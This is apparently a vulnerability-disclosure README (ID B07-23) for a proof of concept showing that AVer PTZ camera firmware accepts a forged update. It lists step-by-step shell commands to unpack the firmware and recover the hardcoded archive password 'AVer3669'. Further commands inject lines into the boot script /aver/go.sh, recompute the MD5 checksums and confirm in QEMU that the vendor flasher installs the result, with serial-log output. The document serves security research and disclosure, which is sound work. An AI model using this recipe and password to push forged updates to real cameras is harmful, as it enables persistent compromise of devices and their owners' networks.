# B07-23 PoC — AVer TR211/TR315/TR335/PTZ V2 (v0.0.0000.78): forged update accepted by the vendor flasher

Everything below runs unprivileged on the server and only writes inside the chosen `$WORK` directory.
The firmware zip is read-only.

```sh
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH          # 7za, cpio, debugfs(e2fsprogs), python3
WORK=<empty dir>; FW='<path to the firmware zip>'
mkdir -p $WORK/tools $WORK/fw/pkg $WORK/dec $WORK/app
cp <this dir>/*.py <this dir>/*.sh $WORK/tools/

# 1. unpack: ZIP -> tar (update/...) ; recover the 7-Zip password from the flasher
7z x "$FW" -o$WORK/zip && tar -xf $WORK/zip/0.0.0000.78.dat -C $WORK/fw/pkg
python -I $WORK/tools/keycheck.py $WORK/fw/pkg/update/ISP/Bin/thanos          # -> 'AVer3669'
for n in fdt atf uboot kernel ramdisk rootfs appfs; do
  7z x -pAVer3669 $WORK/fw/pkg/update/ISP/Kernel/$n.dat -o$WORK/dec/$n; done

# 2. decode what the PoC needs: lzop initramfs, Android-sparse ext4 images, the vendor boot script
python -I $WORK/tools/unlzop.py    $WORK/dec/ramdisk/rootfs.ramdisk.bin.raw          $WORK/ramdisk.cpio
python -I $WORK/tools/sparse2raw.py $WORK/dec/appfs/appfs.ext4.emmc.bin.raw          $WORK/appfs.raw
python -I $WORK/tools/sparse2raw.py $WORK/dec/rootfs/rootfs.rw.ext4.bin.raw          $WORK/rootfs.raw
debugfs -R "dump /aver/go.sh $WORK/app/go.sh" $WORK/appfs.raw

# 3. forge the update package (appfs with 2 extra lines in /aver/go.sh, MD5s recomputed)
bash $WORK/tools/forge_appfs.sh $WORK          # -> $WORK/poc/isp_forged.tar, $WORK/poc/poc.sha256

# 4. emulation: vendor userland + package on qemu-system-aarch64 -M virt
cp <any arm64 kernel 'Image' that boots on virt, e.g. Ubuntu 6.8.0-31-generic> $WORK/Image
bash $WORK/tools/build_initramfs.sh $WORK      # -> $WORK/lab.cpio.gz (vendor cpio + /usr overlay + lab)
python $WORK/tools/vm_run.py $WORK $WORK/run1 1500   # -> $WORK/run1/console.log (serial console)
```

`guest_init.sh` (PID 1 of the guest) creates the fake eMMC nodes `/dev/mmcblk2pN`, sets
`/mnt/var/partition.cfg` to `aver-boot-part:1`, unpacks the package the way the web `system`
FastCGI does (`tar -C /mnt/update -xvf …`), runs the unmodified vendor flasher
`/mnt/update/update/ISP/Bin/thanos go`, then a negative control (one `.md5` not recomputed) and
prints the result. Expected end of the serial log (see `emu/console.log`, run of 2026-12-29 06:28 CST):

```
[Thanos]do_system: (7za x /mnt/update/update/ISP/Kernel/appfs.dat -pAVer3669 -o/mnt/sky)
[Thanos]compare_integrity 225, md5_build=b1b0a9bfc95d56805109135d164d2fb3, result=b1b0a9bfc95d56805109135d164d2fb3 size=201326592
[Thanos]update_ext4_partition: 476 md5 /dev/mmcblk2p6 ok
[Thanos]do_system: (echo -n aver-boot-part:2 > /mnt/var/partition.cfg)
[Thanos][nvt] isp done
[Thanos]update_raw_partition: 547 md5 /dev/mmcblk2p8 fail        <- negative control
[lab] whole 192 MB partition scan: 2 marker line(s)
```

The forged image is not byte-reproducible (`debugfs` stamps the current time into the inode), so the
MD5 values of a new build differ; the values of the recorded run are in `emu/`.

Files: `keycheck.py` (static password derivation), `unlzop.py`, `sparse2raw.py`, `raw2sparse.py`,
`forge_appfs.sh`, `build_initramfs.sh`, `guest_init.sh`, `vm_run.py`,
`verify_vendor_package.txt` (password + `7z t` + MD5 table of the genuine package),
`emu/console.log` (full serial log), `emu/qemu.cmd`, `emu/qemu.status`, `emu/go_sh.diff`,
`emu/forged_package.sha256`, `emu/kernel.sha256`.
